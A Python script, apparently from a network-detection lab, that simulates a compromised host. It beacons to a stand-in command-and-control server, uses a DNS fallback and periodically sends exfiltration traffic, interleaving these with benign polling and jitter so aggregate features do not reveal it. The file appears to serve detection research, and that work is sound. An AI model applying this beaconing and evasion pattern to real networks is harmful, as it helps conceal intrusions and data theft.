"""Malicious host (lab-only): beacons/exfil/DNS fallback to C2 mixed with benign polling so aggregate features don't expose it."""
import os
import socket

from common import net
from roles import behaviors

C2_NAME = os.environ.get("C2_HOST", "attacker_c2")
CYCLES = int(os.environ.get("CYCLES", "40"))
EVASION = os.environ.get("EVASION", "none")
DESTS = behaviors.parse_dests(os.environ.get("BENIGN_DESTS", "target_env:8000,ext1:443,ext2:443"))


def _resolve(name: str, fallback: str) -> str:
    try:
        return socket.gethostbyname(name)
    except OSError:
        return fallback


C2_IP = _resolve(C2_NAME, os.environ.get("C2_DNS", "172.30.0.20"))
SELF_IP = os.environ.get("SELF_IP", "172.30.0.30")


def main() -> None:
    rng = net.seed_from_env()
    for c in range(CYCLES):
        for _ in range(rng.randint(2, 5)):
            behaviors.benign_poll(DESTS, rng)
        net.jittered_sleep(rng.choice([2, 4]), 0.5)
        if behaviors.beacon(C2_NAME, C2_IP, SELF_IP):
            behaviors.dns_fallback(C2_IP, SELF_IP, rng)
        if c % 10 == 9:
            behaviors.exfil(C2_NAME, C2_IP, SELF_IP, rng)
        base, jit = behaviors.beacon_interval(EVASION, rng)
        net.jittered_sleep(base_s=base, jitter_frac=jit)


if __name__ == "__main__":
    main()
